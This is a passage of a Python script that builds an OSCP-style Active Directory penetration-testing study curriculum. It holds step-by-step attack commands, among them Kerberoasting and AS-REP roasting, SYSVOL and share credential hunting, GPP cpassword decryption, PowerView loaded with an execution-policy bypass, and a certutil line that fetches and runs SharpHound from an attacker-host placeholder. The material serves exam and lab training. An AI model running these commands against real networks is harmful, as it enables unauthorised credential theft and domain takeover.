#!/usr/bin/env python3
"""Rebuild the AD assume-breach methodology for OSCP Atlas V4.

Replaces the 13-item "AD Set: Initial Enumeration" phase with a numbered,
decision-driven workflow, a separate unauthenticated fallback, and a reference
phase for demoted tooling.

Task ids are deliberately REUSED wherever a V4 step is the successor of a v3
task, because saved progress, evidence notes and recorded output are keyed by
id. Only genuinely new steps get new ids.

Idempotent: run it as often as you like. Run build-curriculum.py afterwards.
"""
import json, io, os, sys

HERE = os.path.dirname(os.path.abspath(__file__))
SRC = os.path.join(HERE, 'curriculum.json')

WORKFLOW = 'AD Set: Assume-Breach Workflow'
FALLBACK = 'AD Set: Unauthenticated Fallback'
REFERENCE = 'Reference: AD Enumeration Tooling'
OLD_PHASE = 'AD Set: Initial Enumeration'

C = lambda cmd, expl: {'cmd': cmd, 'explanation': expl}


def items():
    """The V4 AD workflow, in execution order."""
    return [

# ── 1 ─────────────────────────────────────────────────────────────────────────
{
 'id': 'v3-ad-identify', 'phase': WORKFLOW, 'step': 1, 'env': 'kali',
 'title': 'Fingerprint the assigned hosts',
 'objective': 'Establish which of your assigned IPs are alive and what each one '
   'runs, before you touch the domain at all.',
 'description': 'Assume-breach hands you target IPs and a credential, but not the '
   'domain name, the DC, or which host is which. You discover that by '
   'fingerprinting. Scan only the IPs you were assigned.',
 'prereqs': [{'text': 'Assigned target IPs entered in the workspace', 'need': 'target'}],
 'commands': [
   C('nmap -p88,135,139,389,445,464,636,3268,3389,5985 -sV -Pn $IP',
     'Fingerprints the AD-relevant ports on the ONE host in Target IP — repeat per assigned host'),
   C('sudo nmap -p- --min-rate 4000 -Pn $IP -oN nmap-full-$IP.txt',
     'Full TCP range on this single host, so nothing non-standard is missed'),
 ],
 'expected': 'A per-host service list. On a DC expect 88 (Kerberos), 389/636 (LDAP), '
   '3268 (Global Catalog) and 445 open together. Member servers usually show 135/139/445 '
   'and often 3389 or 5985.',
 'interpretation': 'Each scan above covers the single host currently in Target IP, not '
   'the whole set — switch workspace and rerun for each assigned IP. Ports tell you the '
   'role: Kerberos and LDAP together mean you are almost certainly looking at a domain '
   'controller. Absence of 5985 means nothing about whether a host is a DC.',
 'decision': [
   {'set': 'done_find', 'when': 'Every assigned host fingerprinted and its open ports recorded'},
   {'set': 'review',    'when': 'A host did not respond at all — confirm the IP and that your VPN route is up'},
 ],
 'alternatives': [
   {'cmd': 'nxc smb $SUBNET',
    'explanation': 'Sweeps the whole /24 for SMB hosts',
    'note': 'SCOPE WARNING: this reaches beyond your assigned IPs. Only run it if the '
            'exam or lab guide puts the subnet in scope.'},
   {'cmd': 'nmap -sn $SUBNET',
    'explanation': 'Ping sweep of the /24',
    'note': 'Same scope warning. Prefer scanning the IPs you were actually given.'},
 ],
},

# ── 2 ─────────────────────────────────────────────────────────────────────────
{
 'id': 'v4-ad-02-dc', 'phase': WORKFLOW, 'step': 2, 'env': 'kali',
 'title': 'Identify the domain and the domain controller',
 'objective': 'Learn the domain name (FQDN and NetBIOS), the DC hostname, and which '
   'assigned IP is the DC.',
 'description': 'Everything downstream — Kerberos, LDAP base DNs, BloodHound — needs the '
   'real domain name and the DC address. An unauthenticated SMB probe usually gives you '
   'all of it for free.',
 'prereqs': [{'text': 'Hosts fingerprinted (step 1)', 'need': 'target'}],
 'commands': [
   C('nxc smb $IP',
     'No credential needed: the SMB banner returns hostname, domain and signing state'),
 ],
 'expected': "A banner line such as: SMB  $IP  445  DC01  [*] Windows Server 2022 Build 20348 "
   "(name:DC01) (domain:corp.local) (signing:True) (SMBv1:False)",
 'interpretation': 'name: is the hostname, domain: is the AD domain. A host advertising '
   'Kerberos (88) and LDAP (389) and requiring SMB signing is the domain controller. '
   'WinRM (5985) is NOT a requirement for a domain controller — it is merely common in labs, '
   'so do not use its presence or absence to decide. Put the domain into the workspace '
   'Domain field and mark the DC host Role = AD · DC: every command below then fills in '
   'the real values instead of placeholders.',
 'decision': [
   {'set': 'done_find',  'when': 'Domain name and DC identified, and both recorded in the workspace'},
   {'set': 'review',     'when': 'SMB returns a hostname but no domain — the host may be standalone, or signing may block the null probe'},
 ],
 'alternatives': [
   {'cmd': 'nmap -p389 --script ldap-rootdse $IP',
    'explanation': 'RootDSE leaks the naming context (base DN) without credentials'},
   {'cmd': 'ldapsearch -x -H ldap://$IP -s base -b "" namingContexts defaultNamingContext',
    'explanation': 'Anonymous RootDSE read — returns DC=corp,DC=local style base DN'},
   {'cmd': 'nxc smb $IP -u user -p \'password\' -d domain.local',
    'explanation': 'If the null probe is refused, an authenticated probe returns the same banner'},
 ],
},

# ── 3 ─────────────────────────────────────────────────────────────────────────
{
 'id': 'v3-ade-0', 'phase': WORKFLOW, 'step': 3, 'env': 'kali',
 'title': 'Resolve names and sync time',
 'objective': 'Make Kerberos usable: the DC resolvable by name, and your clock inside '
   "the DC's tolerance.",
 'description': 'Kerberos authenticates to service names, not IPs, and refuses tickets '
   'when clocks drift more than five minutes. Both failures look like mysterious auth '
   'errors later, so fix them now.',
 'prereqs': [
   {'text': 'Domain name known (step 2)', 'need': 'domain'},
   {'text': 'DC host marked Role = AD · DC', 'need': 'dc'},
 ],
 'commands': [
   C('echo "$DC_IP  $DC_HOST.domain.local domain.local $DC_HOST" | sudo tee -a /etc/hosts',
     'Adds the DC under its FQDN, the bare domain and its short name'),
   C('sudo rdate -n $DC_IP || sudo ntpdate -u $DC_IP',
     "Aligns your clock to the DC's — rdate ships with Kali, ntpdate may need installing"),
 ],
 'expected': 'The /etc/hosts line echoed back, and a time value returned by the sync '
   'command. `nslookup $DC_HOST.domain.local` or a plain `ping $DC_HOST` should then resolve.',
 'interpretation': 'If Kerberos tools later return KRB_AP_ERR_SKEW your clock has drifted '
   'again — re-run the sync. KDC_ERR_S_PRINCIPAL_UNKNOWN or a name that will not resolve '
   'usually means the /etc/hosts entry is missing or misspelled. NTLM-based commands '
   '(most nxc usage) work without either fix, which is why this step is easy to skip and '
   'then painful.',
 'decision': [
   {'set': 'done',    'when': 'DC resolves by name and the clock is synced'},
   {'set': 'blocked', 'when': 'Time sync refused and Kerberos tooling returns skew errors'},
 ],
 'alternatives': [
   {'cmd': 'sudo timedatectl set-ntp off && sudo rdate -n $DC_IP',
    'explanation': 'Stops systemd re-syncing your clock to real time and undoing the DC alignment'},
   {'cmd': 'echo "nameserver $DC_IP" | sudo tee /etc/resolv.conf',
    'explanation': 'Uses the DC as DNS resolver instead of maintaining /etc/hosts by hand',
    'note': 'This replaces your DNS config for the whole box. Keep a copy of the original.'},
 ],
},

# ── 4 ─────────────────────────────────────────────────────────────────────────
{
 'id': 'v3-ad-0', 'phase': WORKFLOW, 'step': 4, 'env': 'kali',
 'title': 'Validate the starting credential',
 'objective': 'Prove the handed credential actually authenticates to the domain, before '
   'building anything on top of it.',
 'description': 'Set the credential as the active cred in Loot first — every command on '
   'every card then fills it in automatically. Validate against the DC, because a domain '
   'credential that works anywhere works there.',
 'prereqs': [
   {'text': 'Starting credential saved in Loot and set active', 'need': 'cred'},
   {'text': 'Domain name known (step 2)', 'need': 'domain'},
   {'text': 'DC identified (step 2)', 'need': 'dc'},
 ],
 'commands': [
   C("nxc smb $DC_IP -u user -p 'password' -d domain.local",
     'The single authoritative check that this credential is valid in the domain'),
 ],
 'expected': 'SMB  $DC_IP  445  DC01  [+] domain.local\\user:password — the [+] is the '
   'whole result. "(Pwn3d!)" additionally means that account is a local admin on that host.',
 'interpretation': 'A [+] means valid. STATUS_LOGON_FAILURE means the credential is wrong '
   '— re-read it for transcription errors before assuming it is dead. '
   'STATUS_ACCOUNT_LOCKED_OUT means stop: do not spray or retry, you will keep it locked. '
   'STATUS_PASSWORD_MUST_CHANGE means the credential is genuine but needs resetting '
   '(smbpasswd -r $DC_IP -U user). STATUS_NOT_SUPPORTED usually means NTLM is disabled and '
   'you must authenticate with Kerberos instead. Note the distinction that matters all the '
   'way down this workflow: a tool erroring is not the same as a tool working and finding nothing.',
 'decision': [
   {'set': 'done_find', 'when': '[+] returned — credential valid; record it as validated in Loot'},
   {'set': 'blocked',   'when': 'Account locked out, or must-change-password blocks use'},
   {'set': 'review',    'when': 'Credential rejected — verify the exact string, the domain, and whether it is a local rather than domain account'},
 ],
 'alternatives': [
   {'cmd': "nxc smb $IP -u user -p 'password' --local-auth",
    'explanation': 'Treats the credential as a LOCAL account on that host instead of a domain account'},
   {'cmd': "impacket-getTGT domain.local/user:password -dc-ip $DC_IP",
    'explanation': 'Validates via Kerberos and yields a .ccache — the fallback when NTLM is refused',
    'note': 'Then: export KRB5CCNAME=user.ccache and add -k -no-pass to impacket commands.'},
   {'cmd': "nxc ldap $DC_IP -u user -p 'password' -d domain.local",
    'explanation': 'Confirms the credential over LDAP as well, which some hardened DCs allow when SMB is restricted'},
 ],
},

# ── 5 ─────────────────────────────────────────────────────────────────────────
{
 'id': 'v4-ad-05-hosts', 'phase': WORKFLOW, 'step': 5, 'env': 'kali',
 'title': 'Authenticated host and service enumeration',
 'objective': 'Establish, for every assigned host, whether your credential authenticates '
   'and whether it grants local administrator.',
 'description': 'One validated domain credential rarely has the same rights everywhere. '
   'This is the step that finds the host where you are unexpectedly an admin.',
 'prereqs': [
   {'text': 'Credential validated (step 4)', 'need': 'cred'},
   {'text': 'More than one assigned host in the workspace', 'need': 'hosts'},
 ],
 'commands': [
   C("nxc smb $IP -u user -p 'password' -d domain.local",
     'Authenticates to this host — "(Pwn3d!)" means local admin here'),
   C("nxc_plus -t $IP -u user -p 'password' -d domain.local",
     'Your wrapper: sweeps SMB, LDAP, WinRM, MSSQL, RDP and SSH with the one credential'),
 ],
 'expected': 'A [+] per host you can authenticate to, with "(Pwn3d!)" appended where the '
   'account is a local admin. Protocols that refuse the credential simply return [-].',
 'interpretation': '(Pwn3d!) on any host is the single most valuable finding in this phase '
   '— it means code execution, and usually credentials in memory. A [+] without (Pwn3d!) '
   'still matters: it confirms the account is a valid domain principal on that box. Record '
   'which protocols answered on which host; WinRM or RDP access decides how you will '
   'return later.',
 'decision': [
   {'set': 'done_find', 'when': 'Authentication results recorded for every assigned host, with admin rights noted'},
   {'set': 'done_none', 'when': 'Credential authenticates but grants no local admin anywhere — a complete, useful result'},
   {'set': 'review',    'when': 'A host refuses the credential while others accept it — may be a local-only or restricted account'},
 ],
 'alternatives': [
   {'cmd': "nxc winrm $IP -u user -p 'password' -d domain.local",
    'explanation': 'Checks WinRM specifically — a [+] here means evil-winrm will give you a shell'},
   {'cmd': "nxc mssql $IP -u user -p 'password' -d domain.local",
    'explanation': 'Domain credential against MSSQL — often overlooked, and a common route to SYSTEM'},
   {'cmd': "nxc rdp $IP -u user -p 'password' -d domain.local",
    'explanation': 'Confirms RDP before you spend time on xfreerdp'},
 ],
},

# ── 6 ─────────────────────────────────────────────────────────────────────────
{
 'id': 'v3-ade-5', 'phase': WORKFLOW, 'step': 6, 'env': 'kali',
 'title': 'SMB shares and accessible resources',
 'objective': 'Find every share your credential can read, and get the files out of the '
   'interesting ones.',
 'description': 'Moved early deliberately: shares are the cheapest route to a second '
   'credential in the OSCP AD set. Scripts, installer configs and handover notes left on '
   'a readable share routinely hold passwords.',
 'prereqs': [{'text': 'Credential validated (step 4)', 'need': 'cred'}],
 'commands': [
   C("nxc smb $IP -u user -p 'password' -d domain.local --shares",
     'Lists shares on this host with your READ/WRITE permission against each'),
   C("nxc smb $IP -u user -p 'password' -d domain.local -M spider_plus",
     'Walks every readable share and indexes the filenames to /tmp — read the JSON, then fetch what looks useful'),
 ],
 'expected': 'A share table: ADMIN$, C$, IPC$ and NETLOGON/SYSVOL are default. Anything '
   'else — Dev, Backups, Finance, Software — is what you came for. READ or WRITE appears '
   'beside the shares you can use.',
 'interpretation': 'A readable non-default share is a finding. SYSVOL and NETLOGON exist '
   'only on a domain controller, so target those at $DC_IP; a member server answers '
   'NT_STATUS_BAD_NETWORK_NAME for them, which is expected and not an error on your part. '
   'WRITE access to a share reachable by other users is a lateral-movement opportunity, not '
   'just a finding. If the share list is only the defaults with no readable extras, this '
   'check is complete and found nothing — that is a result, not a failure.',
 'decision': [
   {'set': 'done_find', 'when': 'Readable non-default shares found and their contents pulled and searched'},
   {'set': 'done_none', 'when': 'Only default shares, nothing readable beyond them — check complete'},
   {'set': 'review',    'when': 'Shares listed but access denied throughout — revisit with a better credential later'},
 ],
 'alternatives': [
   {'cmd': "smbclient //$DC_IP/SYSVOL -U 'domain.local/user%password' -c 'recurse;prompt;mget *'",
    'explanation': 'Recursively downloads SYSVOL from the DC — scripts there often contain credentials'},
   {'cmd': "grep -rniE 'password|passwd|credential|secret|cpassword' ./ 2>/dev/null",
    'explanation': 'Searches everything you downloaded for credential material'},
   {'cmd': "smbmap -H $IP -u user -p 'password' -d domain.local -r --depth 3",
    'explanation': 'Alternative share browser with a readable recursive tree'},
   {'cmd': "nxc smb $IP -u user -p 'password' -d domain.local --spider_plus --share 'ShareName'",
    'explanation': 'Indexes one named share rather than all of them'},
 ],
},

# ── 7 ─────────────────────────────────────────────────────────────────────────
{
 'id': 'v3-ad-2', 'phase': WORKFLOW, 'step': 7, 'env': 'kali',
 'title': 'LDAP: users, groups, computers and account properties',
 'objective': 'Build the domain inventory — who exists, which groups matter, which hosts '
   'are joined, and which accounts carry risky properties.',
 'description': 'One consolidated LDAP pass. This replaces what used to be three separate '
   'tasks running the same queries through nxc, ldapsearch and windapsearch; the raw and '
   'third-party equivalents are under Alternatives if you need them.',
 'prereqs': [
   {'text': 'Credential validated (step 4)', 'need': 'cred'},
   {'text': 'DC identified — LDAP lives on the DC', 'need': 'dc'},
 ],
 'commands': [
   C("nxc ldap $DC_IP -u user -p 'password' -d domain.local --users",
     'Every user account with its description, last-set and lockout state'),
   C("nxc ldap $DC_IP -u user -p 'password' -d domain.local -M get-desc-users",
     'Just the description fields — administrators really do leave passwords here'),
   C("nxc ldap $DC_IP -u user -p 'password' -d domain.local --password-not-required --trusted-for-delegation",
     'Flags accounts exempt from password policy, and hosts trusted for unconstrained delegation'),
 ],
 'expected': 'A user list with descriptions, then a (possibly empty) set of accounts '
   'carrying the queried flags. A valid credential against a healthy DC always returns the '
   'user list; an empty result for a flag query means no accounts carry that flag.',
 'interpretation': 'Read the descriptions first — that is where a free second credential '
   'most often sits. On the flags: PASSWD_NOTREQD means the account is exempt from the '
   'password-length requirement, NOT that its password is blank; it is worth testing an '
   'empty password and worth noting, but it proves nothing by itself. adminCount=1 is '
   'stamped on an account that is, or once was, in a protected group, and AdminSDHolder '
   'leaves it set after the account is removed from that group — so treat it as "worth '
   'investigating", never as proof of current privilege; confirm present membership by '
   'reading the group itself. Unconstrained delegation on a computer is a serious finding '
   'worth following up in BloodHound.',
 'decision': [
   {'set': 'done_find', 'when': 'User, group and computer inventory captured, with notable account properties recorded'},
   {'set': 'done_none', 'when': 'Inventory captured and no accounts carry risky properties — complete, nothing to chase'},
   {'set': 'review',    'when': 'LDAP binds but returns far fewer objects than expected — you may be reading a filtered OU, so re-check the base DN'},
 ],
 'alternatives': [
   {'cmd': "ldapsearch -x -H ldap://$DC_IP -D 'user@domain.local' -w 'password' -b 'DC=domain,DC=local' '(objectClass=user)' sAMAccountName description",
    'explanation': 'Raw LDAP equivalent — use when you need a filter nxc does not expose'},
   {'cmd': "ldapsearch -x -H ldap://$DC_IP -D 'user@domain.local' -w 'password' -b 'DC=domain,DC=local' '(&(objectClass=user)(adminCount=1))' sAMAccountName memberOf",
    'explanation': 'Accounts stamped adminCount=1, with memberOf so you can check CURRENT membership'},
   {'cmd': "nxc ldap $DC_IP -u user -p 'password' -d domain.local --groups",
    'explanation': 'Group inventory, including the membership of the privileged groups'},
   {'cmd': "nxc ldap $DC_IP -u user -p 'password' -d domain.local --computers",
    'explanation': 'Domain-joined computer accounts with their OS versions'},
   {'cmd': "nxc ldap $DC_IP -u user -p 'password' -d domain.local --pass-pol",
    'explanation': 'Password and lockout policy — read this BEFORE any spraying so you do not lock accounts'},
 ],
},

# ── 8 ─────────────────────────────────────────────────────────────────────────
{
 'id': 'v3-ade-6', 'phase': WORKFLOW, 'step': 8, 'env': 'kali',
 'title': 'Kerberos account and service configuration',
 'objective': 'Identify accounts whose Kerberos configuration is attackable: service '
   'accounts with SPNs, accounts without pre-authentication, and delegation settings.',
 'description': 'SPN discovery and the Kerberos account checks are one phase, because they '
   'read the same attributes and lead to the same two attacks — Kerberoasting and AS-REP '
   'roasting.',
 'prereqs': [
   {'text': 'Credential validated (step 4)', 'need': 'cred'},
   {'text': 'Time synced with the DC (step 3) — Kerberos is clock-sensitive', 'need': 'dc'},
 ],
 'commands': [
   C('impacket-GetUserSPNs domain.local/user:password -dc-ip $DC_IP',
     'Lists USER accounts with a registered SPN — these are the Kerberoastable ones'),
   C('impacket-GetNPUsers domain.local/ -usersfile users.txt -dc-ip $DC_IP -no-pass',
     'AS-REP roasting: accounts with pre-auth disabled hand out a crackable hash with no credential at all'),
 ],
 'expected': 'GetUserSPNs prints a table of ServicePrincipalName, Name, MemberOf and '
   'PasswordLastSet, or nothing but the header. GetNPUsers either prints $krb5asrep$ hashes '
   'or reports that each user has pre-authentication enabled.',
 'interpretation': 'GetUserSPNs enumerates SPNs registered on USER accounts only, and that '
   'is the point: user-account passwords are human-chosen and crackable. Computer accounts '
   'also hold SPNs, but their passwords are 120-character machine-generated values, so '
   'roasting them is not worthwhile — do not confuse the two. A registered SPN proves only '
   'that the SPN is registered in AD; it does not prove the service is currently running or '
   'reachable, so confirm with a port scan before treating it as a live target. An empty '
   'result here is a genuine, complete finding: this domain has no conventional service '
   'accounts to roast. Mark it "Complete — no findings" and move on, rather than re-running '
   'the command with different tools.',
 'decision': [
   {'set': 'done_find', 'when': 'SPN or AS-REP hashes obtained — hand them to hashcat and record the result'},
   {'set': 'done_none', 'when': 'Command ran cleanly and no user accounts carry SPNs / no accounts lack pre-auth — the check is COMPLETE'},
   {'set': 'blocked',   'when': 'KRB_AP_ERR_SKEW or principal-unknown errors — fix time sync and name resolution in step 3 first'},
 ],
 'alternatives': [
   {'cmd': "nxc ldap $DC_IP -u user -p 'password' -d domain.local --kerberoasting kerb.out",
    'explanation': 'Finds and roasts SPN accounts in one step, writing hashes to a file'},
   {'cmd': "nxc ldap $DC_IP -u user -p 'password' -d domain.local --asreproast asrep.out",
    'explanation': 'AS-REP roasting driven from your validated credential instead of a username list'},
   {'cmd': "ldapsearch -x -H ldap://$DC_IP -D 'user@domain.local' -w 'password' -b 'DC=domain,DC=local' '(&(objectClass=user)(servicePrincipalName=*))' sAMAccountName servicePrincipalName",
    'explanation': 'Raw LDAP view of user-account SPNs — note the objectClass=user filter that excludes computers'},
   {'cmd': 'hashcat -m 13100 kerb.out /usr/share/wordlists/rockyou.txt',
    'explanation': 'Cracks Kerberoast (TGS-REP) hashes. AS-REP hashes are mode 18200.'},
 ],
},

# ── 9 ─────────────────────────────────────────────────────────────────────────
{
 'id': 'v3-ad-1', 'phase': WORKFLOW, 'step': 9, 'env': 'kali',
 'title': 'BloodHound collection and relationship analysis',
 'objective': 'Collect the domain graph and read the shortest path from what you hold to '
   'Domain Admin.',
 'description': 'Moved early: ten minutes in the graph routinely saves an hour of guessing '
   'which host to attack next. Collect as your validated user, then re-collect later as any '
   'account you gain.',
 'prereqs': [
   {'text': 'Credential validated (step 4)', 'need': 'cred'},
   {'text': 'DC reachable by name and clock synced (step 3)', 'need': 'dc'},
 ],
 'commands': [
   C("bloodhound-python -u 'user' -p 'password' -d domain.local -ns $DC_IP -c All --zip",
     'Collects the graph from Kali and writes a zip ready to upload'),
 ],
 'expected': 'Progress lines per collection method, then a zip such as '
   '20261125_bloodhound.zip. Some methods reporting partial or failed collection is normal '
   'for a non-privileged account.',
 'interpretation': '-c All asks for every collection method; it does not guarantee you '
   'receive every relationship. As an ordinary domain user you reliably get objects, group '
   'memberships, ACLs and trusts, while session and local-group data depend on remote '
   'access to each host and will often be incomplete. Collecting again with higher '
   'privileges improves more than sessions and local admins — it can also expose LAPS '
   'readability, GMSA password reads, certificate templates and ACLs your first pass could '
   'not see. So treat an early graph as a partial map and re-collect after every privilege '
   'gain. Load the zip, then mark your own user as Owned before reading any path.',
 'decision': [
   {'set': 'done_find', 'when': 'Graph collected, uploaded, and a path to higher privilege identified'},
   {'set': 'done_none', 'when': 'Graph collected and analysed, and no path exists from your current account — re-collect after the next credential'},
   {'set': 'blocked',   'when': 'Collection fails against the DC — check name resolution, clock skew and that LDAP is reachable'},
 ],
 'install': 'BloodHound CE and legacy BloodHound are different products with different '
   'ingestors and are not interchangeable. CE (current) runs as a web app and ingests the '
   'zip through its own UI; legacy BloodHound 4.x is a desktop app backed by neo4j. Check '
   'which one you have before collecting.',
 'alternatives': [
   {'cmd': 'sudo docker compose -f /opt/bloodhound/docker-compose.yml up -d',
    'explanation': 'BloodHound CE: starts the stack, then browse http://localhost:8080 and upload the zip under Administration → File Ingest',
    'note': 'CE path. Default credential is admin with a password printed in the container log on first run.'},
   {'cmd': 'bloodhound-ce-python -u \'user\' -p \'password\' -d domain.local -ns $DC_IP -c All --zip',
    'explanation': 'CE-specific collector, if your distribution ships it separately from bloodhound-python'},
   {'cmd': 'neo4j console   # then, in another terminal: bloodhound',
    'explanation': 'LEGACY BloodHound 4.x only: start neo4j, launch the desktop GUI, drag the zip in',
    'note': 'Legacy path. Do not mix legacy zips into CE or vice versa.'},
   {'cmd': 'certutil -urlcache -f http://ATTACKER_IP/SharpHound.exe C:\\Windows\\Temp\\sh.exe && C:\\Windows\\Temp\\sh.exe -c All',
    'explanation': 'Collect from a Windows foothold instead — gets session data a remote collector cannot',
    'note': 'Match the SharpHound version to your BloodHound version: CE and legacy need different builds.'},
   {'cmd': "bloodhound-python -u 'user' -p 'password' -d domain.local -ns $DC_IP -c Session,LoggedOn,LocalAdmin --zip",
    'explanation': 'Re-collect only the host-dependent methods after you gain admin somewhere'},
 ],
},

# ── 10 ────────────────────────────────────────────────────────────────────────
{
 'id': 'v4-ad-10-review', 'phase': WORKFLOW, 'step': 10, 'env': 'either',
 'title': 'Consolidate findings and decide the next move',
 'objective': 'Stop enumerating. Establish what you actually know, what is still assumed, '
   'and what the single best next action is.',
 'description': 'A review gate, not a command. The failure mode this phase exists to '
   'prevent is enumerating in circles while an obvious path sits unread in your own notes.',
 'prereqs': [{'text': 'Steps 1–9 either completed or consciously marked not applicable'}],
 'commands': [
   C('Open the ◈ Findings page and read the AD overview',
     'Hosts, DC, services, validated credentials, accessible resources and outstanding checks in one view'),
 ],
 'expected': 'A clear statement you can say out loud: which hosts exist, which is the DC, '
   'which credentials are validated where, what you can read, and which checks returned '
   'nothing.',
 'interpretation': 'Separate confirmed facts from assumptions. "The credential works on the '
   'DC" is confirmed if you saw a [+]. "This service account is privileged" is an assumption '
   'until you have read the group membership. Anything unverified either becomes a check you '
   'run now, or an assumption you write down and stop relying on. If every check is complete '
   'and nothing points forward, go to step 11 for the conditional checks, then step 13.',
 'decision': [
   {'set': 'done_find', 'when': 'A specific next action identified, with the evidence behind it recorded'},
   {'set': 'review',    'when': 'No path forward yet — work step 11, then re-read this page'},
 ],
},

# ── 11 ────────────────────────────────────────────────────────────────────────
{
 'id': 'v3-ade-4', 'phase': WORKFLOW, 'step': 11, 'env': 'kali',
 'title': 'Conditional: domain trusts',
 'objective': 'Determine whether this domain trusts another that is in scope.',
 'conditional': {'when': 'the assigned target list spans more than one domain or forest, '
   'or BloodHound shows a trust edge. A single-domain OSCP AD set does not need this.'},
 'description': 'Trusts only matter if there is somewhere else to go. In the standard '
   'three-host OSCP AD set there usually is not.',
 'prereqs': [{'text': 'Credential validated (step 4)', 'need': 'cred'}],
 'commands': [
   C("nxc ldap $DC_IP -u user -p 'password' -d domain.local -M enum_trusts",
     'Enumerates trust relationships from the DC'),
 ],
 'expected': 'A list of trusted domains with direction and transitivity, or no output at '
   'all if the domain trusts nothing.',
 'interpretation': 'No trusts is the normal and expected answer in a single-domain lab — '
   'that is a complete check with no findings, not a failure. An inbound or bidirectional '
   'trust to a domain in your assigned scope is a genuine pivot opportunity; a trust to '
   'something outside your scope is out of bounds and must not be touched.',
 'decision': [
   {'set': 'done_none', 'when': 'No trusts, or none inside the assigned scope — check complete'},
   {'set': 'done_find', 'when': 'An in-scope trust exists and is recorded'},
   {'set': 'na',        'when': 'Single-domain target set — this check does not apply'},
 ],
 'alternatives': [
   {'cmd': "ldapsearch -x -H ldap://$DC_IP -D 'user@domain.local' -w 'password' -b 'CN=System,DC=domain,DC=local' '(objectClass=trustedDomain)'",
    'explanation': 'Reads the trustedDomain objects directly'},
   {'cmd': 'nltest /domain_trusts /all_trusts',
    'explanation': 'From a Windows foothold — built in, no tooling required',
    'note': 'Windows host only.'},
 ],
},
{
 'id': 'v3-ade-7', 'phase': WORKFLOW, 'step': 11, 'env': 'kali',
 'title': 'Conditional: Group Policy and SYSVOL secrets',
 'objective': 'Find credentials left in Group Policy, and GPOs you can modify.',
 'conditional': {'when': 'you can read SYSVOL, or BloodHound shows a writable GPO. '
   'Skip it if SYSVOL is unreadable.'},
 'description': 'The high-value, low-effort part is the GPP cpassword check — an AES key '
   'Microsoft published, so any cpassword you find is trivially decryptable.',
 'prereqs': [
   {'text': 'Credential validated (step 4)', 'need': 'cred'},
   {'text': 'SYSVOL readable on the DC (step 6)', 'need': 'dc'},
 ],
 'commands': [
   C("nxc smb $DC_IP -u user -p 'password' -d domain.local -M gpp_autologin -M gpp_password",
     'Hunts both GPP autologon credentials and cpassword values in SYSVOL'),
 ],
 'expected': 'A decrypted credential, or no output. No output means SYSVOL held no GPP '
   'secrets.',
 'interpretation': 'A recovered cpassword is a working credential — validate it (step 4) '
   'and then re-run the workflow from step 4 as that identity. No GPP secrets is the common '
   'case on a patched domain and is a complete check. Writable GPO permissions are an '
   'escalation route, but confirm them in BloodHound rather than inferring from file ACLs.',
 'decision': [
   {'set': 'done_find', 'when': 'A credential recovered from Group Policy — validate it and loop to step 13'},
   {'set': 'done_none', 'when': 'SYSVOL searched, no GPP secrets present — check complete'},
   {'set': 'na',        'when': 'SYSVOL not readable with the credentials you hold'},
 ],
 'alternatives': [
   {'cmd': "grep -rniE 'cpassword' ./SYSVOL/ 2>/dev/null",
    'explanation': 'Manual search of a SYSVOL copy you already downloaded in step 6'},
   {'cmd': 'gpp-decrypt <cpassword-value>',
    'explanation': 'Decrypts a cpassword string you found by hand'},
 ],
},
{
 'id': 'v3-ade-8', 'phase': WORKFLOW, 'step': 11, 'env': 'kali',
 'title': 'Conditional: Machine Account Quota',
 'objective': 'Read the configured machine-account quota, for attacks that need to create '
   'a computer account.',
 'conditional': {'when': 'you are specifically considering RBCD or a shadow-credentials '
   'style attack that requires creating a computer account. It is not a routine enumeration step.'},
 'description': 'Worth a single command when the graph suggests delegation abuse, and worth '
   'skipping otherwise.',
 'prereqs': [{'text': 'Credential validated (step 4)', 'need': 'cred'}],
 'commands': [
   C("nxc ldap $DC_IP -u user -p 'password' -d domain.local -M maq",
     'Reads the ms-DS-MachineAccountQuota attribute from the domain object'),
 ],
 'expected': 'A single value, commonly MachineAccountQuota: 10 (the default) or 0 on a '
   'hardened domain.',
 'interpretation': 'ms-DS-MachineAccountQuota is the configured number of computer accounts '
   'a non-privileged user is permitted to create. It is a quota, not a remaining allowance '
   '— the value tells you the configured limit, and nothing about how many have already '
   'been created or how many you have left. A value of 0 means you cannot create a NEW '
   'computer account, but it does not categorically prevent RBCD: that attack needs control '
   'of some principal with an SPN, which can equally be an existing computer account you '
   'already own, or any object whose msDS-AllowedToActOnBehalfOfOtherIdentity you can write. '
   'So read 0 as "this particular route is closed", not "delegation abuse is impossible".',
 'decision': [
   {'set': 'done_find', 'when': 'Quota is non-zero — creating a computer account is available if you need it'},
   {'set': 'done_none', 'when': 'Quota is 0 — note it and look for an existing principal you control instead'},
   {'set': 'na',        'when': 'Not pursuing a delegation-based attack'},
 ],
 'alternatives': [
   {'cmd': "ldapsearch -x -H ldap://$DC_IP -D 'user@domain.local' -w 'password' -b 'DC=domain,DC=local' -s base 'ms-DS-MachineAccountQuota'",
    'explanation': 'Reads the attribute directly from the domain object'},
 ],
},

# ── 12 ────────────────────────────────────────────────────────────────────────
{
 'id': 'v3-ad-2a', 'phase': WORKFLOW, 'step': 12, 'env': 'windows',
 'title': 'Windows-host enumeration from a foothold',
 'objective': 'Enumerate the domain from inside, using the access a Windows session gives '
   'you that a remote Kali tool cannot.',
 'conditional': {'when': 'you already hold an interactive session on an authorised lab '
   'Windows host. There is nothing to do here until then.'},
 'description': 'PowerView and SharpView run on the host, in your session, which is why '
   'they see session and token data that remote collection misses. This phase lives here, '
   'after the Kali-side workflow, because it is gated on access you may not have yet.',
 'prereqs': [
   {'text': 'An interactive shell on an authorised lab Windows host'},
   {'text': 'Credential validated (step 4)', 'need': 'cred'},
 ],
 'commands': [
   C('powershell -ep bypass\n. .\\PowerView.ps1',
     'Loads PowerView in the current session — everything below is a PowerView cmdlet'),
   C('Get-DomainUser -Properties samaccountname,description | fl',
     'User inventory with descriptions, read with your session token'),
 ],
 'expected': 'PowerView loads with no output, then each cmdlet returns objects. An error '
   'about execution policy means the -ep bypass was dropped.',
 'interpretation': 'Treat what you see here as authoritative for the current host and '
   'session, and as a useful cross-check for the LDAP inventory from step 7. If Defender '
   'removes PowerView.ps1 on write, run it from memory with the download-string form in '
   'Alternatives. Findings here feed back into step 13.',
 'decision': [
   {'set': 'done_find', 'when': 'Enumerated from the foothold and new objects or ACLs recorded'},
   {'set': 'na',        'when': 'No Windows foothold yet — revisit after initial access'},
 ],
 'install': 'PowerView ships with Kali at '
   '/usr/share/windows-resources/powersploit/Recon/PowerView.ps1 but must be transferred to '
   'the target. SharpView is a separate compiled .NET port and is not in Kali — download a '
   'release build yourself.',
 'alternatives': [
